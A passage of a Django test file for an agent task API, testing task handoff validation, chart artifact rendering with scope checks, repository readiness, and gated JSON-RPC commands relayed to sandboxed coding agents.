        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    @parameterized.expand(
        [
            ("unknown_user", 999999, status.HTTP_400_BAD_REQUEST),
            ("self_handoff", None, status.HTTP_400_BAD_REQUEST),
            ("missing_user", "missing", status.HTTP_400_BAD_REQUEST),
            ("non_int_user", "not-a-number", status.HTTP_400_BAD_REQUEST),
        ]
    )
    def test_handoff_target_validation(self, _name, user_arg, expected_status):
        task = self.create_task(created_by=self.user)
        payload = {} if user_arg == "missing" else {"user": self.user.id if user_arg is None else user_arg}

        response = self.client.post(self._handoff_url(task), payload, format="json")

        self.assertEqual(response.status_code, expected_status)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_rejects_user_outside_the_organization(self):
        outsider = User.objects.create_user(
            email=f"outsider-{uuid.uuid4()}@example.com", first_name="Out", password="password"
        )
        task = self.create_task(created_by=self.user)

        response = self.client.post(self._handoff_url(task), {"user": outsider.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_by_non_owner_of_team_origin_task_returns_404(self):
        # task_control_q lets any project user DRIVE team-owned system tasks (origin
        # product fallbacks); handing off is stricter: only the owner can give a task
        # away, and a task with no owner has nobody who may hand it off.
        system_task = Task.objects.create(
            team=self.team,
            title="Signal brief",
            origin_product=Task.OriginProduct.SIGNALS_SCOUT,
            created_by=None,
        )
        colleague = self.create_organization_user("colleague")

        response = self.client.post(self._handoff_url(system_task), {"user": colleague.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        system_task.refresh_from_db()
        self.assertIsNone(system_task.created_by_id)

    def test_handoff_rejects_recipient_without_project_access(self):
        # Org membership alone isn't project access (private projects under access
        # control): the recipient must pass the same check that decides what they can
        # open, otherwise they'd end up owning a task they can't see.
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)

        with patch.object(Team, "all_users_with_access", return_value=User.objects.none()):
            response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_strips_borrowed_mcp_credential_owner(self):
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        task.origin_product = Task.OriginProduct.SIGNALS_SCOUT
        task.state = {"mcp_builtin_agent": "signals_scout", "mcp_credential_owner_id": self.user.id, "other": 1}
        task.save()

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertNotIn("mcp_credential_owner_id", task.state or {})
        self.assertEqual((task.state or {}).get("other"), 1)


class TestLivingArtifactChartRequestValidation(SimpleTestCase):
    @parameterized.expand(
        [
            ("both", {"name": "c", "query": {"kind": "TrendsQuery"}, "insight_id": 1}),
            ("neither", {"name": "c"}),
        ]
    )
    def test_requires_exactly_one_of_query_or_insight_id(self, _name, body):
        serializer = TaskRunLivingArtifactChartRequestSerializer(data=body)
        self.assertFalse(serializer.is_valid())
        self.assertIn("query", serializer.errors)


class TestTaskRunLivingArtifactChartAPI(BaseTaskAPITest):
    CHART_QUERY: ClassVar[dict[str, Any]] = TASK_ANALYTICS_QUERY
    DELIVERY_URL = "https://app.dev/exporter/export-1.png?token=abc"

    def _post_chart(self, scopes, body):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        return self._post_chart_to_run(scopes, body, task=task, run_id=str(run.id))

    def _auth_headers(self, scopes):
        api_key_value = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            user=self.user,
            label="chart test key",
            secure_value=hash_key_value(api_key_value),
            scopes=scopes,
        )
        self.client.force_authenticate(None)
        return {"authorization": f"Bearer {api_key_value}"}

    def _post_chart_to_run(self, scopes, body, *, task, run_id):
        return self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run_id}/living_artifacts/chart/",
            body,
            format="json",
            headers=self._auth_headers(scopes),
        )

    def _teammates_experiments_run(self):
        # Experiments tasks are team-readable but stay creator-driven, so a teammate may read
        # this run's artifacts and must not be able to mutate them.
        task = Task.objects.create(
            team=self.team,
            created_by=self.create_organization_user("experiment-ender"),
            title="Clean up feature flag my-experiment-flag",
            description="Opened on experiment end",
            origin_product=Task.OriginProduct.EXPERIMENTS,
        )
        return task, TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

    def _post_chart_with_session(self, body):
        # Session auth skips scope enforcement, so the query-access check is the only gate here.
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        self.client.force_authenticate(self.user)
        return self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/chart/",
            body,
            format="json",
        )

    def _rendered_asset(self, **kwargs):
        asset = MagicMock(id=321, exception=None, **kwargs)
        asset.get_subscription_delivery_content_url.return_value = self.DELIVERY_URL
        return asset

    @parameterized.expand([("task_write_only", ["task:write"]), ("query_read_only", ["query:read"])])
    def test_rejects_key_missing_either_scope(self, _name, scopes):
        response = self._post_chart(scopes, {"name": "Chart", "query": self.CHART_QUERY})
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)

    def _artifact_response(self):
        return {
            "id": "a1",
            "task_id": "t1",
            "run_id": "r1",
            "team_id": self.team.id,
            "name": "Chart",
            "artifact_type": "file",
            "adapter": "slack_file",
            "status": "active",
            "location": {},
            "metadata": {},
            "current_version": 1,
            "versions": [],
        }

    @patch("products.tasks.backend.presentation.views.api.tasks_facade.create_task_run_living_artifact")
    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_renders_and_registers_artifact_with_both_scopes(self, mock_render, mock_create):
        mock_asset = self._rendered_asset()
        mock_render.return_value = (mock_asset, b"png-bytes")
        mock_create.return_value = (self._artifact_response(), None)
        response = self._post_chart(["task:write", "query:read"], {"name": "Chart", "query": self.CHART_QUERY})
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()
        self.assertEqual(data["export_asset_id"], 321)
        mock_render.assert_called_once()
        render_kwargs = mock_render.call_args.kwargs
        self.assertEqual(render_kwargs["team"], self.team)
        self.assertEqual(render_kwargs["created_by"], self.user)
        self.assertIsNone(render_kwargs["insight_id"])
        sent_query = render_kwargs["export_context"]["source"]
        self.assertEqual(sent_query["kind"], "InsightVizNode")
        self.assertEqual(sent_query["source"]["kind"], self.CHART_QUERY["source"]["kind"])
        self.assertEqual(sent_query["source"]["series"], self.CHART_QUERY["source"]["series"])
        expected_url = absolute_uri(f"/project/{self.team.id}/insights/new") + f"#q={quote(json.dumps(sent_query))}"
        self.assertEqual(data["url"], expected_url)
        # The delivery token authenticates anonymously and bypasses the org's
        # publicly-shared-resources setting, so it must not be minted here and persisted
        # where any task:read reader could lift it.
        mock_asset.get_subscription_delivery_content_url.assert_not_called()
        self.assertEqual(
            mock_create.call_args.kwargs["artifact"],
            {
                "name": "Chart.png",
                "artifact_type": TaskArtifactType.FILE,
                "adapter": TaskArtifactAdapter.SLACK_FILE,
                "content_type": "image/png",
                "content_bytes": b"png-bytes",
                "metadata": {"posthog_url": expected_url},
                # Beside metadata, not inside it: metadata is caller-writable, and this id is
                # what lets delivery mint an anonymous url for the asset.
                "export_asset_id": 321,
            },
        )

    @parameterized.expand(
        [
            (
                "dataviz_node",
                {"kind": "DataVisualizationNode", "source": {"kind": "HogQLQuery", "query": "SELECT 1"}},
                "InsightVizNode",
            ),
            ("bare_hogql", {"kind": "HogQLQuery", "query": "SELECT 1"}, "InsightVizNode"),
            (
                "datatable_node",
                {"kind": "DataTableNode", "source": {"kind": "HogQLQuery", "query": "SELECT 1"}},
                "InsightVizNode",
            ),
            ("string_query", "SELECT 1", "InsightVizNode"),
            ("list_kind", {"kind": ["TrendsQuery"]}, "InsightVizNode"),
            (
                "invalid_source_kind",
                {"kind": "InsightVizNode", "source": {"kind": "NotAQuery"}},
                "Invalid insight query",
            ),
            # Reaches upgrade(), which raises TypeError comparing a str version against an int.
            (
                "unupgradable_version",
                {"kind": "InsightVizNode", "source": {"kind": "TrendsQuery", "version": "abc"}},
                "Invalid insight query",
            ),
        ]
    )
    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_non_chartable_queries_rejected_before_render(self, _name, query, expected_error, mock_render):
        response = self._post_chart(["task:write", "query:read"], {"name": "Chart", "query": query})
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn(expected_error, response.json()["error"])
        mock_render.assert_not_called()

    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_unknown_run_rejected_before_render(self, mock_render):
        response = self._post_chart_to_run(
            ["task:write", "query:read"],
            {"name": "Chart", "query": self.CHART_QUERY},
            task=self.create_task(),
            run_id="00000000-0000-0000-0000-000000000000",
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        mock_render.assert_not_called()

    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_render_failure_returns_typed_400(self, mock_render):
        mock_render.return_value = (MagicMock(id=322, exception="Query exploded"), None)
        response = self._post_chart(["task:write", "query:read"], {"name": "Chart", "query": self.CHART_QUERY})
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Chart render failed")

    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_render_value_error_surfaces_message_as_400(self, mock_render):
        mock_render.side_effect = ValueError("Insight not found")
        response = self._post_chart(["task:write", "query:read"], {"name": "Chart", "insight_id": 404})
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Insight not found")

    @patch("products.tasks.backend.presentation.views.api.tasks_facade.create_task_run_living_artifact")
    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_renders_saved_insight_and_links_to_it(self, mock_render, mock_create):
        asset = self._rendered_asset(insight_id=7)
        asset.insight.short_id = "ins123"
        mock_render.return_value = (asset, b"png-bytes")
        mock_create.return_value = (self._artifact_response(), None)
        response = self._post_chart(["task:write", "query:read"], {"name": "Saved chart", "insight_id": 7})
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        expected_url = absolute_uri(f"/project/{self.team.id}/insights/ins123")
        self.assertEqual(response.json()["url"], expected_url)
        render_kwargs = mock_render.call_args.kwargs
        self.assertEqual(render_kwargs["insight_id"], 7)
        self.assertIsNone(render_kwargs["export_context"])
        self.assertEqual(mock_create.call_args.kwargs["artifact"]["name"], "Saved chart.png")
        self.assertEqual(
            mock_create.call_args.kwargs["artifact"]["metadata"],
            {"posthog_url": expected_url},
        )
        self.assertEqual(mock_create.call_args.kwargs["artifact"]["export_asset_id"], 321)

    @patch("products.tasks.backend.presentation.views.api.tasks_facade.create_task_run_living_artifact")
    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_registration_error_returns_typed_400(self, mock_render, mock_create):
        asset = self._rendered_asset()
        mock_render.return_value = (asset, b"png-bytes")
        mock_create.return_value = (None, "Slack channel not connected")
        response = self._post_chart(["task:write", "query:read"], {"name": "Chart", "query": self.CHART_QUERY})
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Slack channel not connected")
        asset.delete.assert_called_once()

    @patch("products.tasks.backend.presentation.views.api.tasks_facade.create_task_run_living_artifact")
    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_run_vanishing_before_registration_returns_404(self, mock_render, mock_create):
        mock_render.return_value = (self._rendered_asset(), b"png-bytes")
        mock_create.return_value = (None, None)
        response = self._post_chart(["task:write", "query:read"], {"name": "Chart", "query": self.CHART_QUERY})
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @patch(
        "products.access_control.backend.facade.user_access_control.UserAccessControl.check_access_level_for_resource"
    )
    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_session_auth_without_query_access_is_rejected(self, mock_render, mock_check):
        mock_check.side_effect = lambda resource, required_level: resource != "query"
        response = self._post_chart_with_session({"name": "Chart", "query": self.CHART_QUERY})
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        mock_render.assert_not_called()

    @patch("products.tasks.backend.presentation.views.api.render_png_export")
    def test_charting_a_readable_but_uncontrollable_run_returns_404(self, mock_render):
        task, run = self._teammates_experiments_run()
        response = self._post_chart_to_run(
            ["task:write", "query:read"],
            {"name": "Chart", "query": self.CHART_QUERY},
            task=task,
            run_id=str(run.id),
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        mock_render.assert_not_called()

    def test_listing_artifacts_on_a_readable_run_still_allowed(self):
        task, run = self._teammates_experiments_run()
        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/",
            headers=self._auth_headers(["task:read"]),
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)


class TestTaskRepositoryReadinessAPI(BaseTaskAPITest):
    @patch("products.tasks.backend.facade.api.compute_repository_readiness")
    def test_repository_readiness_endpoint(self, mock_compute):
        mock_compute.return_value = {
            "repository": "posthog/posthog",
            "classification": "backend_service",
            "excluded": False,
            "coreSuggestions": {
                "state": "ready",
                "estimated": True,
                "reason": "ok",
                "evidence": {},
            },
            "replayInsights": {
                "state": "not_applicable",
                "estimated": True,
                "reason": "n/a",
                "evidence": {},
            },
            "errorInsights": {
                "state": "ready",
                "estimated": True,
                "reason": "ok",
                "evidence": {},
            },
            "overall": "ready",
            "evidenceTaskCount": 1,
            "windowDays": 7,
            "generatedAt": "2026-01-01T00:00:00+00:00",
            "cacheAgeSeconds": 0,
        }

        response = self.client.get(
            "/api/projects/@current/tasks/repository_readiness/",
            {
                "repository": "posthog/posthog",
                "window_days": "7",
                "refresh": "false",
            },
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["repository"], "posthog/posthog")
        mock_compute.assert_called_once()

    def test_repository_readiness_requires_repository(self):
        response = self.client.get("/api/projects/@current/tasks/repository_readiness/")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)


@override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
class TestTaskRunCommandAPI(BaseTaskAPITest):
    def _command_url(self, task, run):
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/command/"

    def _make_user_message(self, content="Hello agent", request_id="req-1"):
        return {
            "jsonrpc": "2.0",
            "method": "user_message",
            "params": {"content": content},
            "id": request_id,
        }

    def _make_cancel(self, request_id="req-cancel"):
        return {"jsonrpc": "2.0", "method": "cancel", "id": request_id}

    def _create_run_with_sandbox(self, task, sandbox_url="http://localhost:9999", connect_token=None):
        state = {"sandbox_url": sandbox_url, "mode": "interactive"}
        if connect_token:
            state["sandbox_connect_token"] = connect_token
        return TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state=state,
        )

    def _open_sandbox_session(self, run, sandbox_id="sandbox-1"):
        now = django_timezone.now()
        run.state = {**(run.state or {}), "sandbox_id": sandbox_id}
        run.save(update_fields=["state", "updated_at"])
        return SandboxSession.objects.unscoped().create(
            team=self.team,
            task_run=run,
            sandbox_id=sandbox_id,
            cpu_cores=1,
            memory_gb=1,
            ttl_seconds=3600,
            created_at=now,
            ttl_expires_at=now + timedelta(hours=1),
        )

    def _mock_agent_response(self, mock_post, body, status_code=200):
        mock_resp = MagicMock()
        mock_resp.status_code = status_code
        mock_resp.ok = 200 <= status_code < 300
        mock_resp.json.return_value = body
        mock_resp.text = json.dumps(body) if isinstance(body, dict) else str(body)
        mock_post.return_value = mock_resp

    def test_command_rejects_unsupported_acp_method_for_pi_task(self):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "close",
                "id": "req-1",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "close is not supported for Pi tasks.")

    @parameterized.expand(
        [
            ("permission_response", {"requestId": "request-1", "optionId": "allow"}),
            ("set_config_option", {"configId": "effort", "value": "high"}),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_acp_session_commands_for_pi_task(self, method, params, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "req-1", "result": {}})
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "params": params, "id": "req-1"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(mock_post.call_args.kwargs["json"]["method"], method)

    @parameterized.expand(
        [
            ("desktop", ARRAY_APP_CLIENT_ID_DEV, None, TaskClientProvenance.POSTHOG_DESKTOP),
            ("mobile", POSTHOG_DESKTOP_MOBILE_APP_CLIENT_ID_US, None, TaskClientProvenance.POSTHOG_MOBILE),
            ("web", ARRAY_APP_CLIENT_ID_DEV, TaskClientProvenance.POSTHOG_WEB, TaskClientProvenance.POSTHOG_WEB),
            ("session", None, None, TaskClient.SLACK),
        ]
    )
    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_user_message_records_last_client(
        self,
        _name: str,
        client_id: str | None,
        header: TaskClientProvenance | None,
        expected: TaskClient | TaskClientProvenance,
        _mock_signal_followup,
    ) -> None:
        task = self.create_task()
        Task.objects.filter(id=task.id).update(last_client=TaskClient.SLACK)
        run = self._create_run_with_sandbox(task)
        client = self._oauth_client(client_id) if client_id else self.client
        headers: dict[str, Any] = {"HTTP_X_POSTHOG_CLIENT_PROVENANCE": header} if header else {}

        response = client.post(self._command_url(task, run), self._make_user_message(), format="json", **headers)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual(task.last_client, expected)

    @parameterized.expand(
        [
            (
                "acp_permission",
                Task.Runtime.ACP,
                "permission_response",
                {"requestId": "perm-1", "optionId": "allow"},
                {"jsonrpc": "2.0", "id": "p1", "result": {"resolved": True}},
                TaskClientProvenance.POSTHOG_DESKTOP,
            ),
            (
                "pi_mcp_permission",
                Task.Runtime.PI,
                "pi/rpc",
                {
                    "command": {
                        "id": "p1",
                        "type": "mcp_permission_response",
                        "requestId": "perm-1",
                        "decision": "allow",
                    }
                },
                {"jsonrpc": "2.0", "id": "p1", "result": {"resolved": True}},
                TaskClientProvenance.POSTHOG_DESKTOP,
            ),
            (
                "pi_mcp_permission_error",
                Task.Runtime.PI,
                "pi/rpc",
                {
                    "command": {
                        "id": "p1",
                        "type": "mcp_permission_response",
                        "requestId": "perm-1",
                        "decision": "allow",
                    }
                },
                {"jsonrpc": "2.0", "id": "p1", "error": {"code": -32000, "message": "No pending request"}},
                TaskClient.SLACK,
            ),
            (
                "pi_dialog_answer",
                Task.Runtime.PI,
                "pi/rpc",
                {"command": {"id": "p1", "type": "extension_ui_response", "confirmed": True}},
                {"jsonrpc": "2.0", "id": "p1", "result": {"resolved": True}},
                TaskClientProvenance.POSTHOG_DESKTOP,
            ),
            (
                "pi_dialog_cancel",
                Task.Runtime.PI,
                "pi/rpc",
                {"command": {"id": "p1", "type": "extension_ui_response", "cancelled": True}},
                {"jsonrpc": "2.0", "id": "p1", "result": {"resolved": True}},
                TaskClient.SLACK,
            ),
            (
                "pi_control_command",
                Task.Runtime.PI,
                "pi/rpc",
                {"command": {"id": "p1", "type": "get_state"}},
                {"jsonrpc": "2.0", "id": "p1", "result": {}},
                TaskClient.SLACK,
            ),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_permission_answer_records_last_client(
        self,
        _name: str,
        runtime: Task.Runtime,
        method: str,
        params: dict,
        agent_body: dict,
        expected: TaskClient | TaskClientProvenance,
        mock_post,
    ) -> None:
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, agent_body)
        task = self.create_task(runtime=runtime)
        Task.objects.filter(id=task.id).update(last_client=TaskClient.SLACK)
        run = self._create_run_with_sandbox(task)

        response = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV).post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "params": params, "id": "p1"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual(task.last_client, expected)

    @parameterized.expand([("claude", True), ("claude", False), ("codex", True), ("codex", False)])
    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_signals_user_message(self, adapter, subscription_owner_matches, mock_signal_followup):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        run.state.update(
            {
                f"{adapter}_model_access": "own-subscription",
                f"{adapter}_subscription_user_id": self.user.id if subscription_owner_matches else self.user.id + 1,
            }
        )
        run.save(update_fields=["state"])

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
            HTTP_X_POSTHOG_CLIENT_PLATFORM="mobile",
        )

        if not subscription_owner_matches:
            assert response.status_code == status.HTTP_403_FORBIDDEN
            task.refresh_from_db()
            self.assertNotIn(self.user.id, (task.state or {}).get("mobile_push_user_ids", []))
            mock_signal_followup.assert_not_called()
            return
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual((task.state or {})["mobile_push_user_ids"], [self.user.id])
        data = response.json()
        self.assertEqual(data["jsonrpc"], "2.0")
        self.assertTrue(data["result"]["queued"])

        mock_signal_followup.assert_called_once_with(
            run.workflow_id, "Hello agent", [], "req-1", self.user.id, None, steer=False
        )

    @patch("products.tasks.backend.mobile_push.record_mobile_pickup", side_effect=RuntimeError("database unavailable"))
    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_successful_message_survives_mobile_pickup_persistence_failure(self, mock_signal, mock_pickup):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
            HTTP_X_POSTHOG_CLIENT_PLATFORM="mobile",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertTrue(response.json()["result"]["queued"])
        mock_signal.assert_called_once()
        mock_pickup.assert_called_once()

    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_signals_steer_intent(self, mock_signal_followup):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "user_message",
                "params": {"content": "Change direction", "steer": True},
                "id": "req-steer",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_signal_followup.assert_called_once_with(
            run.workflow_id, "Change direction", [], "req-steer", self.user.id, None, steer=True
        )

    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_user_message_requires_code_access(self, mock_signal_followup):
        self.set_tasks_feature_flag(False)
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        mock_signal_followup.assert_not_called()

    @parameterized.expand(
        [
            ("permission_response", {"requestId": "perm-1", "optionId": "allow"}),
            (
                "mcp_response",
                {
                    "requestId": "relay-1",
                    "server": "playwright",
                    "payload": {"jsonrpc": "2.0", "id": 1, "result": {"content": []}},
                },
            ),
        ]
    )
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_model_resuming_response_requires_code_access(self, method, params, mock_post):
        self.set_tasks_feature_flag(False)
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "params": params, "id": "req-1"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        mock_post.assert_not_called()

    @parameterized.expand(
        [
            (
                "permission_response",
                Task.Runtime.ACP,
                "permission_response",
                {"requestId": "perm-1", "optionId": "allow"},
                False,
                status.HTTP_200_OK,
            ),
            (
                "permission_response_posthog_ai_denied",
                Task.Runtime.ACP,
                "permission_response",
                {"requestId": "perm-1", "optionId": "allow"},
                True,
                status.HTTP_403_FORBIDDEN,
            ),
            (
                "pi_permission_response",
                Task.Runtime.PI,
                "pi/rpc",
                {"command": {"id": "req-1", "type": "permission_response", "optionId": "allow"}},
                False,
                status.HTTP_200_OK,
            ),
            (
                "mcp_response",
                Task.Runtime.ACP,
                "mcp_response",
                {
                    "requestId": "relay-1",
                    "server": "playwright",
                    "payload": {"jsonrpc": "2.0", "id": 1, "result": {"content": []}},
                },
                False,
                status.HTTP_503_SERVICE_UNAVAILABLE,
            ),
            (
                "pi_prompt",
                Task.Runtime.PI,
                "pi/rpc",
                {"command": {"id": "req-1", "type": "prompt", "message": "continue"}},
                False,
                status.HTTP_503_SERVICE_UNAVAILABLE,
            ),
        ]
    )
    @patch(
        "products.tasks.backend.logic.services.code_usage_gate.get_desktop_access_decision",
        side_effect=DesktopAccessResolutionError("unavailable"),
    )
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_access_resolution_failure_only_allows_permission_responses(
        self,
        _name: str,
        runtime: Task.Runtime,
        method: str,
        params: dict[str, Any],
        posthog_ai_denied: bool,
        expected_status: int,
        mock_post: MagicMock,
        _mock_access: MagicMock,
    ) -> None:
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "req-1", "result": {"accepted": True}})
        task = self.create_task(runtime=runtime)
        if posthog_ai_denied:
            self._posthog_ai_access = tasks_access.PostHogAIAccessDecision.BETA_OFF
            Task.objects.filter(id=task.id).update(origin_product=Task.OriginProduct.POSTHOG_AI)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "params": params, "id": "req-1"},
            format="json",
        )

        self.assertEqual(response.status_code, expected_status)
        if expected_status == status.HTTP_200_OK:
            mock_post.assert_called_once()
        else:
            expected_code = "task_unavailable" if posthog_ai_denied else "desktop_access_unavailable"
            self.assertEqual(response.json()["code"], expected_code)
            mock_post.assert_not_called()

    @parameterized.expand(
        [
            ("prompt",),
            ("steer",),
            ("follow_up",),
            ("bash",),
            ("compact",),
            ("set_model",),
            ("permission_response",),
            ("mcp_permission_response",),
        ]
    )
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_pi_rpc_execution_requires_code_access(self, inner_type, mock_post):
        self.set_tasks_feature_flag(False)
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "pi/rpc",
                "id": "p1",
                "params": {"command": {"id": "p1", "type": inner_type, "message": "go"}},
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        mock_post.assert_not_called()

    @parameterized.expand(
        [
            ("side_question", Task.Runtime.ACP, "side_question", {"question": "why?"}),
            ("pi_prompt", Task.Runtime.PI, "pi/rpc", {"command": {"id": "c1", "type": "prompt", "message": "go"}}),
            ("pi_steer", Task.Runtime.PI, "pi/rpc", {"command": {"id": "c1", "type": "steer", "message": "go"}}),
            (
                "pi_follow_up",
                Task.Runtime.PI,
                "pi/rpc",
                {"command": {"id": "c1", "type": "follow_up", "message": "go"}},
            ),
        ]
    )
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_that_starts_a_turn_is_refused_on_a_done_task(
        self,
        _name: str,
        runtime: Task.Runtime,
        method: str,
        params: dict,
        mock_post: MagicMock,
    ) -> None:
        task = self.create_task(runtime=runtime)
        run = self._create_run_with_sandbox(task)
        Task.objects.filter(pk=task.pk).update(
            profile="user", status=Task.Status.DONE, status_reason=Task.StatusReason.CLOSED
        )

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "id": "c1", "params": params},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        mock_post.assert_not_called()

    @parameterized.expand([("run", "run/", {}), ("bootstrap", "runs/", {"environment": "cloud"})])
    def test_run_and_bootstrap_return_conflict_on_a_done_task(self, _name: str, path: str, body: dict) -> None:
        task = self.create_task()
        Task.objects.filter(pk=task.pk).update(
            profile="user", status=Task.Status.DONE, status_reason=Task.StatusReason.CLOSED
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/{path}", body, format="json")

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        self.assertFalse(task.runs.exists())

    @patch("products.tasks.backend.logic.services.warm.SandboxWarmer.warm", side_effect=tasks_facade.TaskDoneError)
    @patch("products.tasks.backend.facade.api._resolve_cloud_pr_authorship_mode", return_value=(None, None))
    @patch("products.tasks.backend.presentation.views.api.TaskViewSet._warm_enabled", return_value=True)
    def test_warm_resume_returns_empty_when_the_task_is_done(
